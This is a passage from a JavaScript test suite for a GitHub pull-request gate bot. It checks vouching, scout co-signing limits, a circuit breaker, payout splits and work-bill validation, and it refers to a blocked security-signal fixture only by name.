  assertPublishedClean(w.gh);
});

test('Wave 80 a collaborator\'s --scout is their maintainer vouch, as always, and records no Scout Aval in a repository they maintain (W80-RT F-1)', async () => {
  const w = world();
  w.gh.addPr(prMeta(), cleanDiff());
  const r = await w.send('issue_comment', commentEvent({body: `/gitbills vouch ${SHA_A} --scout`, login: 'maintainer-mia', association: 'COLLABORATOR'}));
  assert.deepEqual([r.body.decision, r.body.conclusion, r.body.bond_action], ['pass_maintainer_vouch', 'success', 'maintainer_comment_vouch']);
  assert.deepEqual(r.body.vouch, {by: 'maintainer-mia', head_sha: SHA_A, applied: true});
  assert.deepEqual(r.body.vouch_attempt, {by: 'maintainer-mia', applied: true, recorded: true, persisted: true});
  assert.deepEqual(r.body.scout_attempt, {by: 'maintainer-mia', applied: false, recorded: false, reason: 'repository_collaborator'});
  assert.equal(r.body.scout_aval, undefined, 'no own-repository aval');
  const body = w.sticky()[0].body;
  assert.ok(body.startsWith(`<!-- valun-gate -->\n<!-- valun-vouch:v1 sha=${SHA_A} by=maintainer-mia -->\n## Valun PR Gate: Fast-Tracked by Collaborator Vouch`));
  assert.doesNotMatch(body, /gitbills-scout-aval:v1|Scout Aval recorded/);
  assert.match(body, /^- \*\*Scout Aval:\*\* `@maintainer-mia` commented `\/gitbills vouch <sha> --scout`; not recorded: a repository collaborator's `--scout` is their maintainer vouch here/m);
  const mia = buildContributorStanding(w.standing, 'maintainer-mia', {now: T0});
  assert.deepEqual([mia.open_avals_count, mia.known, mia.vouch_line_capacity, w.standing.avals.size], [0, false, 0, 0]);
});

test('Wave 80 a Scout Aval never co-signs slop, a denounced author, a high or critical security signal, or a pull request that already passes', async () => {
  const w = world();
  earn(w.standing, 'scout-sam');
  w.gh.files.set('.github/VOUCHED.td@main', 'trusted-tom\n-denounced-dan Spammed five repositories\n');
  w.gh.addPr(prMeta({number: 8, title: 'Add agent notes'}), SLOP_DIFF);
  w.gh.addPr(prMeta({number: 9, title: 'Speed up the setup script'}), CURL_DIFF);
  w.gh.addPr(prMeta({number: 10, login: 'denounced-dan'}), cleanDiff());
  w.gh.addPr(prMeta({number: 11, login: 'trusted-tom'}), cleanDiff());
  const cases = [[8, 'newcomer', 'slop_detected', 'a Scout Aval never co-signs a pull request the slop checks reject.'],
    [9, 'newcomer', 'security_blocked', 'a high or critical security signal blocks co-signing.'],
    [10, 'denounced-dan', 'author_denounced', 'the author is denounced in `VOUCHED.td`.'],
    [11, 'trusted-tom', 'already_passes', 'not needed: this pull request already passes.']];
  for (const [number, author, reason, note] of cases) {
    const r = await w.send('issue_comment', commentEvent({body: `/gitbills vouch ${SHA_A} --scout`, number, author}));
    assert.deepEqual(r.body.scout_attempt, {by: 'scout-sam', applied: false, recorded: false, reason}, `#${number}`);
    assert.equal(r.body.scout_aval, undefined);
    assert.ok(w.sticky(number)[0].body.includes(`- **Scout Aval:** \`@scout-sam\` commented \`/gitbills vouch <sha> --scout\`; not recorded: ${note}`), `#${number}`);
  }
  assert.equal(w.standing.avals.size, 0);
  assert.equal(w.pilot.s[STANDING_PILOT_KEY]?.avals, undefined);
  assertPublishedClean(w.gh);
});

test('Wave 80 a new head commit expires the aval (neutral, the line freed) and a push back does not revive it', async () => {
  const w = world();
  earn(w.standing, 'scout-sam');
  w.gh.addPr(prMeta(), cleanDiff());
  const r = await w.send('issue_comment', commentEvent({body: `/gitbills vouch ${SHA_A} --scout`}));
  const avalId = r.body.scout_aval.aval_id;
  w.gh.addPr(prMeta({head: SHA_B}), cleanDiff('test/utf8.test.mjs', 4));
  const sync = await w.send('pull_request', prEvent('synchronize', w.gh.prs.get(7).meta, {before: SHA_A, after: SHA_B}));
  assert.deepEqual([sync.body.scout_aval_expired, sync.body.scout_aval, sync.body.head_sha], [true, undefined, SHA_B]);
  const ended = getScoutAval(w.standing, avalId, {now: T0});
  assert.deepEqual([ended.status, ended.resolution_reason], ['expired', 'head_moved']);
  assert.doesNotMatch(w.sticky()[0].body, /Scout Aval recorded|gitbills-scout-aval:v1/);
  const standing = buildContributorStanding(w.standing, 'scout-sam', {now: T0});
  assert.deepEqual([standing.open_avals_count, standing.stats.scouted_expired, standing.circuit_breaker.resolved_avals], [0, 1, 0], 'neutral: never judged');
  w.gh.addPr(prMeta({head: SHA_A}), cleanDiff());
  const back = await w.send('pull_request', prEvent('synchronize', w.gh.prs.get(7).meta, {before: SHA_B, after: SHA_A}));
  assert.deepEqual([back.body.scout_aval, back.body.scout_aval_expired], [undefined, undefined]);
  assert.equal(w.pilot.s[STANDING_PILOT_KEY].avals[0].status, 'expired', 'the expiry was saved');
});

test('Wave 80 the 22% circuit breaker: judged avals are merged or rejected as slop; it trips above 22% once 3 are judged; neutral endings never count; a tripped scout is refused before any GitHub call', async () => {
  const store = createStandingStore();
  // 2 merged then 1 rejected: 1 of 3 judged (33%) trips it, at the third resolution.
  earn(store, 'ana');
  const ends = settle(store, 'ana', ['merged', 'merged', 'rejected_slop']);
  const ana = buildContributorStanding(store, 'ana', {now: T0 + DAY});
  assert.deepEqual({...ana.circuit_breaker}, {tripped: true, adverse_rate: 0.3333, resolved_avals: 3, rejected_avals: 1,
    min_resolved_avals: 3, max_adverse_rate: 0.22, tripped_at: ends[2].resolved_at});
  assert.deepEqual([ana.stats.scouted_merged_prs, ana.stats.scouted_rejected_prs, ana.stats.adverse_rate, ana.available_avals], [2, 1, 0.3333, 0]);
  assert.equal(ana.vouch_line_capacity, 4, 'the line grew with each scouted merge; the breaker closes it all the same');
  assert.throws(() => coSign(store, 'ana', {now: T0 + DAY}), isError('scout_circuit_breaker_tripped', 403));
  assert.equal(checkScoutEligibility(store, {scoutLogin: 'ana', repo: 'acme/widgets', now: T0 + DAY}).reason, 'scout_circuit_breaker_tripped');
  // Fewer than 3 judged never trip it, even all rejected; the third judged aval decides.
  earn(store, 'bo');
  settle(store, 'bo', ['rejected_slop', 'rejected_slop']);
  assert.equal(buildContributorStanding(store, 'bo', {now: T0 + DAY}).circuit_breaker.tripped, false);
  const third = settle(store, 'bo', ['merged'], T0 + 10_000);
  assert.deepEqual(['tripped', 'tripped_at'].map(k => buildContributorStanding(store, 'bo', {now: T0 + DAY}).circuit_breaker[k]), [true, third[0].resolved_at]);
  // Good-faith closes and expiries are neutral: 2 merged and 5 closed in good faith is a clear line.
  earn(store, 'cy');
  settle(store, 'cy', ['merged', 'closed_good_faith', 'closed_good_faith', 'merged', 'closed_good_faith', 'closed_good_faith', 'closed_good_faith']);
  const cy = buildContributorStanding(store, 'cy', {now: T0 + DAY});
  assert.deepEqual([cy.circuit_breaker.tripped, cy.circuit_breaker.resolved_avals, cy.stats.adverse_rate, cy.stats.scouted_closed_good_faith], [false, 2, 0, 5]);
  // The line itself, in exact arithmetic: 1 of 4 (25%) and 2 of 9 (22.2%) trip it; 1 of 5 (20%) and 11 of 50 (22.0%) do not.
  const boundary = [['dee', 3, 1, true], ['eve', 4, 1, false], ['fay', 7, 2, true], ['gus', 39, 11, false]];
  for (const [login, merged, rejected, tripped] of boundary) {
    earn(store, login);
    settle(store, login, [...Array(merged).fill('merged'), ...Array(rejected).fill('rejected_slop')]);
    const cb = buildContributorStanding(store, login, {now: T0 + DAY}).circuit_breaker;
    assert.deepEqual([cb.tripped, cb.resolved_avals, cb.rejected_avals], [tripped, merged + rejected, rejected], login);
    assert.equal(cb.tripped, rejected / (merged + rejected) > MAX_ADVERSE_RATE, `${login}: adverse_rate > 0.22`);
  }
  // Through the webhook: a tripped scout costs no GitHub call.
  const w = world();
  earn(w.standing, 'scout-sam');
  settle(w.standing, 'scout-sam', ['rejected_slop', 'merged', 'rejected_slop'], T0 - 60_000);
  w.gh.addPr(prMeta(), cleanDiff());
  const refused = await w.send('issue_comment', commentEvent({body: `/gitbills vouch ${SHA_A} --scout`}));
  assert.deepEqual([refused.body.ignored, refused.body.reason, refused.body.scout], [true, 'scout_circuit_breaker_tripped', 'scout-sam']);
  assert.equal(w.gh.calls.length, 0);
});

test('Wave 80 Underwriter Carry: 85% / 10% / 5% on a funded merge with a Scout Aval, 95% / 5% without one, in exact integer cents, the platform taking the rounding', () => {
  const table = [[0, 0, 0, 0, 0], [1, 0, 0, 1, 0], [99, 84, 9, 6, 94], [100, 85, 10, 5, 95], [1000, 850, 100, 50, 950], [12_345, 10_493, 1234, 618, 11_727],
    [MAX_FUNDED_CENTS, 85_000_000_000, 10_000_000_000, 5_000_000_000, 95_000_000_000]];
  for (const [funded, builder, carry, platform, unscoutedBuilder] of table) {
    assert.deepEqual(splitFundedAmount(funded), {funded_amount_cents: funded, builder_payout_cents: builder, carry_earned_cents: carry, platform_fee_cents: platform}, String(funded));
    const plainSplit = splitFundedAmount(funded, {scouted: false});
    assert.deepEqual([plainSplit.builder_payout_cents, plainSplit.carry_earned_cents, plainSplit.platform_fee_cents], [unscoutedBuilder, 0, funded - unscoutedBuilder]);
  }
  for (let f = 0; f <= 20_000; f += 7) {
    const s = splitFundedAmount(f);
    assert.equal(s.builder_payout_cents, Math.floor(f * 0.85), `builder ${f}`);
    assert.equal(s.carry_earned_cents, Math.floor(f * 0.10), `carry ${f}`);
    assert.equal(s.builder_payout_cents + s.carry_earned_cents + s.platform_fee_cents, f);
    assert.ok(s.platform_fee_cents >= Math.floor(f * 0.05) && s.platform_fee_cents - f * 0.05 < 2, `platform ${f}: 5% and under 2 cents of rounding`);
  }
  for (const funded of [-1, 0.5, MAX_FUNDED_CENTS + 1, '100', null, Number.NaN])
    assert.throws(() => splitFundedAmount(funded), isError('invalid_field', 400), String(funded));
  assert.throws(() => splitFundedAmount(100, {carryBps: 1001}), isError('invalid_field', 400));
  // Through the records: the merged commit's aval earns the carry, the builder the payout.
  const store = createStandingStore();
  earn(store, 'scout-sam');
  const aval = recordScoutAval(store, {scoutLogin: 'scout-sam', authorLogin: 'builder-bea', repo: 'acme/widgets', prNumber: 77, headSha: SHA_A, diffSha256: DIFF_1, now: T0});
  const receipt = recordVerifiedMergeReceipt(store, {login: 'builder-bea', repo: 'acme/widgets', prNumber: 77, headSha: SHA_A, diffSha256: DIFF_2,
    scoutLogin: 'scout-sam', fundedAmountCents: 12_345, now: T0 + 1000});
  assert.deepEqual([receipt.scout_login, receipt.scout_aval_id, receipt.funded_amount_cents, receipt.builder_payout_cents, receipt.carry_earned_cents, receipt.platform_fee_cents],
    ['scout-sam', aval.aval_id, 12_345, 10_493, 1234, 618]);
  const settled = getScoutAval(store, aval.aval_id, {now: T0 + 1000});
  assert.deepEqual([settled.status, settled.carry_earned_cents, settled.funded_amount_cents, settled.resolution_reason], ['merged', 1234, 12_345, 'merge_receipt']);
  const sam = buildContributorStanding(store, 'scout-sam', {now: T0 + 1000});
  assert.deepEqual([sam.stats.scouted_merged_prs, sam.stats.carry_earned_cents, sam.vouch_line_capacity], [1, 1234, 3]);
  const bea = buildContributorStanding(store, 'builder-bea', {now: T0 + 1000});
  assert.deepEqual([bea.stats.merged_prs, bea.stats.builder_payout_cents, bea.vouch_line_capacity], [1, 10_493, 0], 'one owner\'s repository opens no line');
  const solo = recordVerifiedMergeReceipt(store, {login: 'builder-bea', repo: 'acme/widgets', prNumber: 78, headSha: SHA_B, diffSha256: DIFF_2, fundedAmountCents: 12_345, now: T0 + 2000});
  assert.deepEqual([solo.scout_login, solo.builder_payout_cents, solo.carry_earned_cents, solo.platform_fee_cents], [null, 11_727, 0, 618]);
});

test('Wave 80 recordScoutAval: never one\'s own pull request, full SHAs only, a line only after a verified merge, 2 open at first and one more per scouted merge up to 10', () => {
  const store = createStandingStore();
  const base = {authorLogin: 'author-x', repo: 'acme/widgets', prNumber: 5, headSha: SHA_A, diffSha256: DIFF_1, now: T0};
  assert.throws(() => recordScoutAval(store, {...base, scoutLogin: 'Author-X'}), isError('scout_self_vouch_refused', 403));
  assert.throws(() => recordScoutAval(store, {...base, scoutLogin: 'newbie'}), isError('scout_no_standing', 403));
  for (const bad of [{headSha: SHA_A.slice(0, 12)}, {headSha: 'z'.repeat(40)}, {diffSha256: DIFF_1.slice(1)}, {repo: 'acme'}, {repo: '../x'},
    {prNumber: 0}, {prNumber: 1.5}, {scoutLogin: 'bad login'}, {scoutLogin: 'helper[bot]'}, {carryBps: 1001}, {carryBps: -1},
    {sponsorLineId: 'gbl_nope'}, {bootstrap: 'yes'}, {now: Number.NaN}])
    assert.throws(() => recordScoutAval(store, {...base, scoutLogin: 'newbie', ...bad}), isError('invalid_field', 400), JSON.stringify(bad));
  // bootstrap lends the starter line of 2.
  const lent = recordScoutAval(store, {...base, scoutLogin: 'newbie', bootstrap: true});
  assert.equal(lent.status, 'open');
  assert.equal(recordScoutAval(store, {...base, scoutLogin: 'newbie', bootstrap: true}).aval_id, lent.aval_id, 'the same aval again');
  assert.throws(() => recordScoutAval(store, {...base, scoutLogin: 'other-scout', bootstrap: true}), isError('scout_aval_exists', 409));
  // A verified merge opens the line: 2 at once, then full.
  earn(store, 'sam');
  assert.equal(checkScoutEligibility(store, {scoutLogin: 'sam', repo: 'acme/widgets', now: T0}).vouch_line_capacity, STARTER_VOUCH_LINE);
  const first = coSign(store, 'sam');
  coSign(store, 'sam');
  assert.throws(() => coSign(store, 'sam'), isError('scout_line_full', 409));
  const e = checkScoutEligibility(store, {scoutLogin: 'sam', repo: 'acme/widgets', now: T0});
  assert.deepEqual([e.ok, e.reason, e.vouch_line_capacity, e.open_avals_count, e.basis], [false, 'scout_line_full', 2, 2, 'record']);
  // A scouted merge frees one and adds one: 1 open of 3.
  resolveScoutAvalOutcome(store, {avalId: first.aval_id, outcome: 'merged', now: T0 + 1});
  coSign(store, 'sam');
  coSign(store, 'sam');
  assert.throws(() => coSign(store, 'sam'), isError('scout_line_full', 409));
  // Up to 10 at most, however many scouted merges.
  earn(store, 'vet');
  settle(store, 'vet', Array(12).fill('merged'));
  const vet = buildContributorStanding(store, 'vet', {now: T0 + DAY});
  assert.deepEqual([vet.stats.scouted_merged_prs, vet.vouch_line_capacity, vet.available_avals], [12, MAX_VOUCH_LINE, MAX_VOUCH_LINE]);
  // resolveScoutAvalOutcome: the same outcome again is the record; another is refused; unknown ids and outcomes too.
  const open = coSign(store, 'vet', {now: T0 + DAY});
  const closed = resolveScoutAvalOutcome(store, {avalId: open.aval_id, outcome: 'closed_good_faith', now: T0 + DAY});
  assert.equal(resolveScoutAvalOutcome(store, {avalId: open.aval_id, outcome: 'closed_good_faith', now: T0 + DAY}).resolved_at, closed.resolved_at);
  assert.throws(() => resolveScoutAvalOutcome(store, {avalId: open.aval_id, outcome: 'rejected_slop'}), isError('scout_aval_resolved', 409));
  assert.throws(() => resolveScoutAvalOutcome(store, {avalId: 'gba_0000000000000000', outcome: 'merged'}), isError('scout_aval_not_found', 404));
  assert.throws(() => resolveScoutAvalOutcome(store, {avalId: open.aval_id, outcome: 'abandoned'}), isError('invalid_field', 400));
  assert.ok(Object.isFrozen(open) && Object.isFrozen(vet) && Object.isFrozen(vet.stats));
});

test('Wave 80 an aval left open 30 days expires (neutral) and frees the line; an aval pinned to an older diff of the same commit expires too', () => {
  const store = createStandingStore();
  earn(store, 'sam');
  const a = coSign(store, 'sam', {now: T0});
  coSign(store, 'sam', {now: T0});
  const later = T0 + SCOUT_AVAL_TTL_MS;
  assert.equal(findOpenScoutAval(store, {repo: 'acme/widgets', prNumber: a.pr_number, now: later - 1}).aval_id, a.aval_id);
  assert.equal(findOpenScoutAval(store, {repo: 'acme/widgets', prNumber: a.pr_number, now: later}), null);
  const sam = buildContributorStanding(store, 'sam', {now: later});
  assert.deepEqual([sam.open_avals_count, sam.stats.scouted_expired, sam.scout_avals[0].status, sam.scout_avals[0].resolution_reason], [0, 2, 'expired', 'aval_ttl']);
  assert.equal(coSign(store, 'sam', {now: later}).status, 'open', 'the line is free again');
  // Same commit, another diff (the base moved under it): the old co-signature ends.
  const b = coSign(store, 'sam', {now: later});
  const ended = expireSupersededScoutAvals(store, {repo: 'acme/widgets', prNumber: b.pr_number, headSha: b.head_sha, diffSha256: DIFF_2, now: later + 1});
  assert.deepEqual(ended.map(x => [x.aval_id, x.status, x.resolution_reason]), [[b.aval_id, 'expired', 'diff_changed']]);
  assert.deepEqual(expireSupersededScoutAvals(store, {repo: 'acme/widgets', prNumber: b.pr_number, headSha: b.head_sha, now: later + 2}), []);
});

test('Wave 80 sponsor-backed newcomer lines: a scout with no record co-signs on the sponsor\'s repositories only, within the pool, until the line ends', async () => {
  const store = createStandingStore();
  const line = grantSponsorNewcomerLine(store, {sponsorLogin: 'acme-devrel', repos: ['Acme/Widgets', 'acme/widgets'], capacity: 2, note: 'Newcomer reviews for Q1', now: T0});
  assert.match(line.line_id, /^gbl_[0-9a-f]{16}$/);
  assert.deepEqual([line.repos, line.capacity, line.drawn, line.remaining, line.active, line.scouts], [['acme/widgets'], 2, 0, 2, true, []]);
  const e = checkScoutEligibility(store, {scoutLogin: 'newbie', repo: 'acme/widgets', findSponsorLine: true, now: T0});
  assert.deepEqual([e.ok, e.basis, e.sponsor_line_id, e.vouch_line_capacity, e.own_capacity], [true, 'sponsor_line', line.line_id, 2, 0]);
  assert.equal(checkScoutEligibility(store, {scoutLogin: 'newbie', repo: 'other/repo', findSponsorLine: true, now: T0}).reason, 'scout_no_standing');
  const drawn = coSign(store, 'newbie', {sponsorLineId: line.line_id});
  assert.equal(drawn.sponsor_line_id, line.line_id);
  assert.throws(() => recordScoutAval(store, {scoutLogin: 'newbie', authorLogin: 'author-x', repo: 'other/repo', prNumber: 1, headSha: SHA_A,
    diffSha256: DIFF_1, sponsorLineId: line.line_id, now: T0}), isError('sponsor_line_not_applicable', 403));
  coSign(store, 'newbie-two', {sponsorLineId: line.line_id});
  assert.throws(() => coSign(store, 'newbie-three', {sponsorLineId: line.line_id}), isError('sponsor_line_exhausted', 409));
  // A good-faith close gives its unit back to the pool.
  resolveScoutAvalOutcome(store, {avalId: drawn.aval_id, outcome: 'closed_good_faith', now: T0 + 1});
  assert.equal(coSign(store, 'newbie-three', {sponsorLineId: line.line_id, now: T0 + 2}).status, 'open');
  assert.throws(() => coSign(store, 'newbie-four', {sponsorLineId: line.line_id, now: T0 + 90 * DAY}), isError('sponsor_line_expired', 410));
  assert.throws(() => coSign(store, 'newbie-four', {sponsorLineId: 'gbl_0000000000000000'}), isError('sponsor_line_not_found', 404));
  // An allow-list names its scouts.
  const named = grantSponsorNewcomerLine(store, {sponsorLogin: 'acme-devrel', repos: ['acme/widgets'], scouts: ['Ana-Dev'], capacity: 5, now: T0});
  assert.equal(coSign(store, 'ana-dev', {sponsorLineId: named.line_id}).sponsor_line_id, named.line_id);
  assert.throws(() => coSign(store, 'bo-dev', {sponsorLineId: named.line_id}), isError('sponsor_line_not_applicable', 403));
  for (const bad of [{repos: []}, {repos: Array(21).fill('a/b')}, {capacity: 0}, {capacity: 1001}, {scouts: ['bad login']}, {sponsorLogin: ''},
    {expiresAt: iso(T0 - 1)}, {expiresAt: iso(T0 + 366 * DAY)}, {note: 'see https://example.com'}, {note: 'paid in wallet credit'}])
    assert.throws(() => grantSponsorNewcomerLine(store, {sponsorLogin: 'acme-devrel', repos: ['acme/widgets'], now: T0, ...bad}), isError('invalid_field', 400), JSON.stringify(bad));
  // Through the webhook: a newcomer with no record of their own co-signs on the sponsored repository.
  const w = world();
  const wl = grantSponsorNewcomerLine(w.standing, {sponsorLogin: 'acme-devrel', repos: ['acme/widgets'], capacity: 3, now: T0 - DAY});
  w.gh.addPr(prMeta(), cleanDiff());
  const r = await w.send('issue_comment', commentEvent({body: `/gitbills vouch ${SHA_A} --scout`, login: 'fresh-face', association: 'FIRST_TIME_CONTRIBUTOR'}));
  assert.deepEqual([r.body.scout_aval.by, r.body.scout_aval.sponsor_line_id, r.body.scout_attempt.recorded], ['fresh-face', wl.line_id, true]);
});

test('Wave 80 Portable Merge Receipts: idempotent, one author per pull request, settling the co-signed aval, expiring the ones on older commits', () => {
  const store = createStandingStore();
  earn(store, 'sam');
  const old = recordScoutAval(store, {scoutLogin: 'sam', authorLogin: 'bea', repo: 'acme/widgets', prNumber: 70, headSha: SHA_B, diffSha256: DIFF_1, now: T0});
  const args = {login: 'bea', repo: 'Acme/Widgets', prNumber: 70, headSha: SHA_A.toUpperCase(), diffSha256: DIFF_2, now: T0 + 1000};
  const receipt = recordVerifiedMergeReceipt(store, args);
  assert.match(receipt.receipt_id, /^gbr_[0-9a-f]{16}$/);
  assert.deepEqual([receipt.protocol, receipt.kind, receipt.login, receipt.repo, receipt.pr_number, receipt.head_sha, receipt.diff_sha256, receipt.merged_at, receipt.pr_url],
    [STANDING_PROTOCOL, 'merge_receipt', 'bea', 'acme/widgets', 70, SHA_A, DIFF_2, iso(T0 + 1000), 'https://github.com/acme/widgets/pull/70']);
  assert.deepEqual([receipt.scout_login, getScoutAval(store, old.aval_id, {now: T0 + 1000}).status], [null, 'expired'], 'an aval on an older commit does not earn the merge');
  assert.deepEqual(recordVerifiedMergeReceipt(store, {...args, now: T0 + 5000}), receipt, 'the same receipt again');
  assert.equal(buildContributorStanding(store, 'bea', {now: T0 + 5000}).stats.merged_prs, 1, 'counted once');
  assert.throws(() => recordVerifiedMergeReceipt(store, {...args, login: 'mallory'}), isError('merge_receipt_conflict', 409));
  assert.throws(() => recordVerifiedMergeReceipt(store, {...args, headSha: SHA_B}), isError('merge_receipt_conflict', 409));
  // The aval names its own scout.
  recordScoutAval(store, {scoutLogin: 'sam', authorLogin: 'bea', repo: 'acme/widgets', prNumber: 71, headSha: SHA_A, diffSha256: DIFF_1, now: T0});
  assert.throws(() => recordVerifiedMergeReceipt(store, {login: 'bea', repo: 'acme/widgets', prNumber: 71, headSha: SHA_A, diffSha256: DIFF_1, scoutLogin: 'zed', now: T0}),
    isError('scout_aval_mismatch', 409));
  const settled = recordVerifiedMergeReceipt(store, {login: 'bea', repo: 'acme/widgets', prNumber: 71, headSha: SHA_A, diffSha256: DIFF_1, now: T0 + 2000});
  assert.equal(settled.scout_login, 'sam', 'the open aval on the merged commit settles without being named');
  // A named scout with no aval on that commit is left out.
  const unnamed = recordVerifiedMergeReceipt(store, {login: 'bea', repo: 'acme/widgets', prNumber: 72, headSha: SHA_A, diffSha256: DIFF_1, scoutLogin: 'sam', now: T0 + 3000});
  assert.equal(unnamed.scout_login, null);
  for (const bad of [{login: 'bea[bot]'}, {repo: 'nope'}, {headSha: 'abc'}, {diffSha256: 'abc'}, {prNumber: -3}, {fundedAmountCents: -1}, {scoutLogin: 'bea'}])
    assert.throws(() => recordVerifiedMergeReceipt(store, {login: 'bea', repo: 'acme/widgets', prNumber: 90, headSha: SHA_A, diffSha256: DIFF_1, now: T0, ...bad}),
      isError('invalid_field', 400), JSON.stringify(bad));
});

test('Wave 80 the webhook records a Portable Merge Receipt from GitHub\'s merged answer and settles the aval; self-merges, owners and bots earn none; a close without merging closes the aval in good faith', async () => {
  const w = world();
  earn(w.standing, 'scout-sam');
  w.gh.addPr(prMeta(), cleanDiff());
  const vouched = await w.send('issue_comment', commentEvent({body: `/gitbills vouch ${SHA_A} --scout`}));
  w.clock.now = T0 + 60_000;
  const merged = w.gh.addPr(prMeta({state: 'closed', merged: true, mergedBy: 'maintainer-mia', mergedAt: iso(T0 + 50_000)}), cleanDiff());
  const savesBefore = w.pilot.saves;
  const r = await w.send('pull_request', prEvent('closed', merged));
  assert.equal(r.status, 200);
  assert.deepEqual([r.body.ok, r.body.merged, r.body.persisted, r.body.head_sha], [true, true, true, SHA_A]);
  const receipt = r.body.merge_receipt;
  assert.deepEqual([receipt.login, receipt.repo, receipt.pr_number, receipt.head_sha, receipt.diff_sha256, receipt.merged_at, receipt.scout_login],
    ['newcomer', 'acme/widgets', 7, SHA_A, auditPrDiff(cleanDiff()).diff_sha256, iso(T0 + 50_000), 'scout-sam']);
  assert.equal(receipt.diff_sha256, vouched.body.scout_aval.diff_sha256, 'the receipt and the aval pin the same diff');
  assert.deepEqual([r.body.scout_aval.aval_id, r.body.scout_aval.status], [vouched.body.scout_aval.aval_id, 'merged']);
  assert.equal(w.pilot.saves, savesBefore + 1);
  assert.equal(w.pilot.s[STANDING_PILOT_KEY].receipts.filter(x => x.repo === 'acme/widgets').length, 1);
  assert.deepEqual([buildContributorStanding(w.standing, 'newcomer', {now: w.clock.now}).vouch_line_capacity,
    buildContributorStanding(w.standing, 'scout-sam', {now: w.clock.now}).stats.scouted_merged_prs], [0, 1],
  'the newcomer\'s first receipt, in one owner\'s repository, opens no line yet (W80-RT F-1)');
  assert.ok(w.gh.calls.some(c => c.headers.Accept === 'application/vnd.github.diff' && c.path.endsWith('/pulls/7')), 'the diff was read back');
  // Refused: merged by its own author, the repository's owner, a bot (before any GitHub call), a private repository.
  const refusals = [[prMeta({number: 20, state: 'closed', merged: true, mergedBy: 'NewComer'}), 'merge_receipt_refused', 'self_merged'],
    [prMeta({number: 21, login: 'owner-olga', association: 'OWNER', state: 'closed', merged: true, mergedBy: 'maintainer-mia'}), 'merge_receipt_refused', 'repository_owner']];
  for (const [meta, reason, detail] of refusals) {
    w.gh.addPr(meta, cleanDiff());
    const refused = await w.send('pull_request', prEvent('closed', meta));
    assert.deepEqual([refused.body.ignored, refused.body.reason, refused.body.detail], [true, reason, detail], detail);
  }
  const calls = w.gh.calls.length;
  const bot = prMeta({number: 22, login: 'helper[bot]', type: 'Bot', state: 'closed', merged: true, mergedBy: 'maintainer-mia'});
  const botR = await w.send('pull_request', prEvent('closed', bot));
  assert.deepEqual([botR.body.reason, botR.body.detail], ['merge_receipt_refused', 'bot_account']);
  const hidden = prMeta({number: 23, isPrivate: true, state: 'closed', merged: true, mergedBy: 'maintainer-mia'});
  assert.equal((await w.send('pull_request', prEvent('closed', hidden))).body.reason, 'private_repository');
  assert.equal(w.gh.calls.length, calls, 'refused before any GitHub call');
  // Closed without merging: the open aval closes in good faith, from the signed payload alone; with none, unsupported_action.
  earn(w.standing, 'scout-zed');
  w.gh.addPr(prMeta({number: 30}), cleanDiff());
  await w.send('issue_comment', commentEvent({body: `/gitbills vouch ${SHA_A} --scout`, login: 'scout-zed', number: 30}));
  const before = w.gh.calls.length;
  const closed = await w.send('pull_request', prEvent('closed', prMeta({number: 30, state: 'closed'})));
  assert.deepEqual([closed.body.merged, closed.body.scout_aval.status, closed.body.scout_aval.by], [false, 'closed_good_faith', 'scout-zed']);
  const none = await w.send('pull_request', prEvent('closed', prMeta({number: 31, state: 'closed'})));
  assert.deepEqual([none.body.ignored, none.body.reason], [true, 'unsupported_action']);
  assert.equal(w.gh.calls.length, before, 'nothing read from GitHub for a close');
  assert.equal(buildContributorStanding(w.standing, 'scout-zed', {now: w.clock.now}).circuit_breaker.resolved_avals, 0, 'a good-faith close is never judged');
});

test('Wave 80 Reciprocal Work Bills: strict fields, plain text only, no forbidden word, listed only once the proposer confirms, at most 5 open per proposer', () => {
  const store = createStandingStore();
  const offer = (over = {}) => ({proposer_login: 'newcomer', target_repo: 'Acme/Widgets', target_pr_number: 7, offer_kind: 'write_repro_tests',
    offer_summary: 'Two failing repro tests for the BOM edge case, ready to merge.', requested_action: 'maintainer_review_48h', now: T0, ...over});
  const bill = createWorkBill(store, offer());
  assert.match(bill.bill_id, /^gbw_[0-9a-f]{16}$/);
  assert.deepEqual([bill.protocol, bill.status, bill.proposer_verified, bill.target_repo, bill.target_pr_url, bill.confirm_command, bill.confirm_by, bill.expires_at],
    [WORK_BILL_PROTOCOL, 'pending_confirmation', false, 'acme/widgets', 'https://github.com/acme/widgets/pull/7', `/gitbills work-bill ${bill.bill_id}`, iso(T0 + DAY), iso(T0 + 14 * DAY)]);
  assert.deepEqual(listWorkBills(store, {now: T0}), [], 'an unconfirmed bill is never listed');
  assert.equal(createWorkBill(store, offer({offer_summary: 'Another wording of the very same offer, in fact.'})).bill_id, bill.bill_id, 'the same offer again');
  assert.throws(() => confirmWorkBill(store, {billId: bill.bill_id, login: 'mallory', repo: 'acme/widgets', prNumber: 7, now: T0}), isError('work_bill_not_yours', 403));
  assert.throws(() => confirmWorkBill(store, {billId: bill.bill_id, login: 'newcomer', repo: 'acme/widgets', prNumber: 8, now: T0}), isError('work_bill_target_mismatch', 409));
  assert.throws(() => confirmWorkBill(store, {billId: 'gbw_0000000000000000', login: 'newcomer', repo: 'acme/widgets', prNumber: 7, now: T0}), isError('work_bill_not_found', 404));
  const open = confirmWorkBill(store, {billId: bill.bill_id, login: 'NewComer', repo: 'acme/widgets', prNumber: 7, now: T0 + 1000});
  assert.deepEqual([open.status, open.proposer_verified, open.confirmed_at], ['open', true, iso(T0 + 1000)]);
  assert.deepEqual(listWorkBills(store, {now: T0 + 1000}).map(b => b.bill_id), [bill.bill_id]);
  assert.deepEqual(listWorkBills(store, {repo: 'acme/widgets', proposer: 'NEWCOMER', now: T0 + 1000}).length, 1);
  assert.deepEqual(listWorkBills(store, {repo: 'other/repo', now: T0 + 1000}), []);
  assert.deepEqual(listWorkBills(store, {now: T0 + 15 * DAY}), [], 'lapsed at expires_at');
  // Every field is checked; unknown fields are refused.
  const bads = [{proposer_login: 'bad login'}, {target_repo: 'widgets'}, {target_pr_number: '7'}, {offer_kind: 'buy_lunch'}, {requested_action: 'merge_now'},
    {offer_summary: 'too short'}, {offer_summary: 'x'.repeat(281)}, {offer_summary: 42}, {expires_at: iso(T0 + 30 * 60_000)}, {expires_at: iso(T0 + 31 * DAY)},
    {expires_at: 'next week'}, {extra_field: 1}, {now: 'later'}];
  for (const bad of bads) assert.throws(() => createWorkBill(store, offer(bad)), isError('invalid_field', 400), JSON.stringify(bad));
  // Plain text only, and none of the forbidden words, also hidden behind zero-width or full-width characters.
  const fullWidth = [...'token'].map(c => String.fromCodePoint(c.charCodeAt(0) + 0xfee0)).join('');
